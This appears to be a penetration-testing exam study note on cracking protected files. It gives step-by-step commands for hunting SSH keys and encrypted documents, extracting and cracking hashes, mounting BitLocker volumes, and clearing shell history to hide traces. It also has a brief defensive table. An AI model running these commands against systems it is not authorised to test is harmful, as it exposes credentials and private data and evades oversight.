# 🔓 18_Cracking_Protected-Files
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

> [!TLDR]
> **WHEN:** Encrypted files (Office, PDF, Archives, SSH keys, BitLocker VHDs) are discovered during post-exploitation or credential hunting.
>
> **FLOW:** IDENTIFY FILE TYPE → EXTRACT HASH (`*2john`) → CRACK (John/Hashcat) → MOUNT / ACCESS
>
> **PRIMARY CHECKS:** `ssh2john`, `zip2john`, `bitlocker2john`, `hashcat -m`, `john --show`, `dislocker`
>
> **GOAL:** Recover plaintext passwords or mount encrypted volumes to access sensitive corporate data, credentials, and configuration files.

---

## 🎯 OBJECTIVE

Systematically identify, extract, and crack protected files and encrypted volumes. By leveraging specialized hash extraction tools (`*2john`) and high-performance cracking engines (John the Ripper, Hashcat), attackers can bypass symmetric encryption (like AES-256) to unlock otherwise inaccessible sensitive information.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Search for common encrypted/protected file extensions
for ext in $(echo ".xls .xls* .xltx .od* .doc .doc* .pdf .pot .pot* .pp* .kdbx .p12 .pfx"); do 
    echo -e "\nFile extension: " $ext
    find / -name *$ext 2>/dev/null | grep -v "lib\|fonts\|share\|core"
done
```

## Manual

### Hunting for SSH Keys
```bash
# Search for SSH private key headers
grep -rnE '^\-{5}BEGIN [A-Z0-9]+ PRIVATE KEY\-{5}$' /* 2>/dev/null

# Common locations
find / -name "id_rsa" -o -name "id_dsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null
find / -name "*.pem" -o -name "*.key" 2>/dev/null
```

> [!CHECK]  
> **Look for:**
> - Files with `.kdbx`, `.pfx`, `.vhd`, or `.7z` extensions.
> - SSH keys prompting for a passphrase: `head -5 private_key.pem | grep "ENCRYPTED"`
> - Corporate naming conventions in filenames (e.g., `Q3_Financials_Encrypted.pdf`).

---

# 🧭 02 — DECISION TREE

```text
                     PROTECTED FILE DISCOVERED
                          │
                          ▼
                 Identify File Type
                 (Office, PDF, Archive, SSH, BitLocker)
                          │
                          ▼
                 Is a *2john tool available?
                    │           │
                   YES          NO (Use Hashcat directly if supported)
                    │           │
                    ▼           ▼
              Extract Hash    Identify Hashcat Mode (-m)
              (e.g., zip2john)      │
                    │               ▼
                    ▼         Format Hash for Hashcat
              Crack with John       │
              (john -w:rockyou)     ▼
                    │         Crack with Hashcat
                    ▼               │
              Cracked?              ▼
                    │         Mount / Extract Contents
                   YES              │
                    │               ▼
                    └─────► Access Sensitive Data
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — SSH Private Keys

> [!WHEN]  
> An encrypted SSH private key (e.g., `id_rsa`) is found, preventing direct SSH access.

### EXPLOIT
```bash
# 1. Extract hash using ssh2john
ssh2john.py SSH.private > ssh.hash

# 2. Crack with John the Ripper
john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash

# 3. Show results
john ssh.hash --show

# ALTERNATIVE: Hashcat (Mode 22931)
ssh2john.py SSH.private | cut -d: -f2 > ssh.hashcat
hashcat -a 0 -m 22931 ssh.hashcat /usr/share/wordlists/rockyou.txt
```

---

## Attack Vector 2 — Office Documents & PDFs

> [!WHEN]  
> Password-protected Microsoft Office files or PDFs are discovered.

### EXPLOIT (Office)
```bash
# Extract hash
office2john.py Protected.docx > protected-docx.hash

# Crack with John
john --wordlist=/usr/share/wordlists/rockyou.txt protected-docx.hash

# ALTERNATIVE: Hashcat
# Office 2007-2013: Mode 9400
# Office 2016-2019: Mode 9500
hashcat -a 0 -m 9500 protected-docx.hash /usr/share/wordlists/rockyou.txt
```

### EXPLOIT (PDF)
```bash
# Extract hash
pdf2john.py Document.pdf > pdf.hash

# ALTERNATIVE: Hashcat
# PDF 1.4-1.6: Mode 10400
# PDF 1.7 Level 3: Mode 10500
hashcat -a 0 -m 10500 pdf.hash /usr/share/wordlists/rockyou.txt
```

---

## Attack Vector 3 — Compressed Archives (ZIP, RAR, 7z)

> [!WHEN]  
> Sensitive data is locked inside password-protected archives.

### EXPLOIT
```bash
# ZIP (Hashcat Mode 13600)
zip2john archive.zip > zip.hash
hashcat -a 0 -m 13600 zip.hash /usr/share/wordlists/rockyou.txt

# RAR (Hashcat Mode 12500)
rar2john archive.rar > rar.hash
hashcat -a 0 -m 12500 rar.hash /usr/share/wordlists/rockyou.txt

# 7-Zip (Hashcat Mode 11600)
7z2john.pl archive.7z > 7z.hash
hashcat -a 0 -m 11600 7z.hash /usr/share/wordlists/rockyou.txt
```

---

## Attack Vector 4 — BitLocker Encrypted Drives (VHD)

> [!WHEN]  
> A Virtual Hard Disk (`.vhd` / `.vhdx`) protected by BitLocker is exfiltrated.

### EXPLOIT
```bash
# 1. Extract hashes from BitLocker VHD
bitlocker2john -i Backup.vhd > backup.hashes

# 2. Isolate the password hash (usually the first one)
grep "bitlocker\$0" backup.hashes > backup.hash

# 3. Crack with Hashcat (Mode 22100)
hashcat -a 0 -m 22100 backup.hash /usr/share/wordlists/rockyou.txt
hashcat -m 22100 backup.hash --show
```

### MOUNTING (Linux)
```bash
# 1. Install dislocker
sudo apt-get install dislocker -y

# 2. Create mount directories
sudo mkdir -p /media/bitlocker /media/bitlockermount

# 3. Set up loop device
sudo losetup -f -P Backup.vhd
# Verify: losetup --all (Note the device, e.g., /dev/loop0)

# 4. Decrypt with cracked password
sudo dislocker /dev/loop0p1 -u<CRACKED_PASSWORD> -- /media/bitlocker

# 5. Mount the decrypted volume
sudo mount -o loop /media/bitlocker/dislocker-file /media/bitlockermount

# 6. Access files
cd /media/bitlockermount && ls -la
```

---

## Attack Vector 5 — Other Protected Files

### EXPLOIT
```bash
# KeePass Databases (Hashcat Mode 13400)
keepass2john Database.kdbx > keepass.hash
hashcat -a 0 -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt

# GPG Files
gpg2john encrypted.gpg > gpg.hash
john --wordlist=/usr/share/wordlists/rockyou.txt gpg.hash

# OpenSSL Encrypted GZIP (Direct Brute Force)
for i in $(cat /usr/share/wordlists/rockyou.txt); do 
    openssl enc -aes-256-cbc -d -in GZIP.gzip -k $i 2>/dev/null | tar xz && echo "Success: $i"
done
```

---

# 🧪 04 — VERIFICATION

After cracking, verify the password and access the data:

```bash
# Verify John results
john zip.hash --show

# Test SSH key
chmod 600 SSH.private
ssh -i SSH.private user@target

# Verify BitLocker mount
df -h | grep bitlockermount
cat /media/bitlockermount/flag.txt
```

> [!SUCCESS]  
> The plaintext password is recovered, or the encrypted volume is successfully mounted, revealing the hidden contents.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving extracted hashes or mounted volumes on the attack machine or target can create forensic artifacts.

### Action
```bash
# 1. Unmount BitLocker volumes
sudo umount /media/bitlockermount
sudo umount /media/bitlocker
sudo losetup -d /dev/loop0

# 2. Delete extracted hash files
rm -f *.hash *.hashes *.hashcat

# 3. Clear cracking history
history -c
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PROTECTED FILE CRACKING WORKFLOW
│
├── 1. Discovery: Find .kdbx, .vhd, .zip, id_rsa, etc.
├── 2. Extraction: Run appropriate *2john tool (e.g., zip2john)
├── 3. Formatting: Clean output for Hashcat (cut -d: -f2) if needed
├── 4. Cracking: john -w:rockyou OR hashcat -a 0 -m <MODE>
├── 5. Access: Mount VHD (dislocker) or unzip with password
└── 6. Cleanup: Unmount volumes, delete hash files
```

---

# ⚡ 07 — QUICK REFERENCE

| File Type | Extraction Tool | Hashcat Mode | Description |
|---|---|---|---|
| **SSH Private Key** | `ssh2john.py` | `22931` | RSA/DSA/EC/OPENSSH |
| **MS Office 2007-2013** | `office2john.py` | `9400` | Office 2007 |
| **MS Office 2016-2019**| `office2john.py` | `9500` | Office 2010/2013/2016+ |
| **PDF 1.4-1.6** | `pdf2john.py` | `10400` | PDF (Portable Document Format) |
| **PDF 1.7 Level 3** | `pdf2john.py` | `10500` | PDF 1.7 Level 3 (Acrobat 9) |
| **ZIP** | `zip2john` | `13600` | WinZip / PKZIP |
| **RAR3** | `rar2john` | `12500` | RAR3-hp |
| **7-Zip** | `7z2john.pl` | `11600` | 7-Zip |
| **KeePass** | `keepass2john` | `13400` | KeePass 1 (AES/Twofish) |
| **BitLocker VHD** | `bitlocker2john`| `22100` | BitLocker (VHD/VHDX) |
| **TrueCrypt** | `truecrypt_volume2john`| `6211` | TrueCrypt Volumes |
| **LUKS** | `luks2john` | `14600` | Linux Unified Key Setup |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Hash Extraction | Execution of `*2john` binaries or Python scripts | Restrict execution of unauthorized cracking tools; monitor process trees. |
| Brute Force Cracking | High GPU/CPU utilization over extended periods | Enforce strong, long passwords (14+ chars) to make brute-force computationally infeasible. |
| Weak Encryption | Use of legacy formats (RAR3, old Office) | Mandate modern encryption standards (AES-256, Office 2016+ formats). |
| BitLocker Mounting | `dislocker` or `losetup` execution | Restrict mounting of external/untrusted virtual disks; monitor for new mount points. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Encryption is only as strong as the password protecting it.** Corporate environments frequently use predictable password patterns (e.g., `Company2024!`, `Q3_Financials`). Always augment standard wordlists (`rockyou.txt`) with targeted, context-aware wordlists generated from the target's metadata, naming conventions, and OSINT. When dealing with large files like BitLocker VHDs, ensure you isolate the correct hash format (`bitlocker$0`) before committing to a long cracking session.

> [!TLDR]  
> **1. Identify File → 2. Extract Hash (*2john) → 3. Format for Hashcat → 4. Crack (Targeted Wordlists) → 5. Mount/Access → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

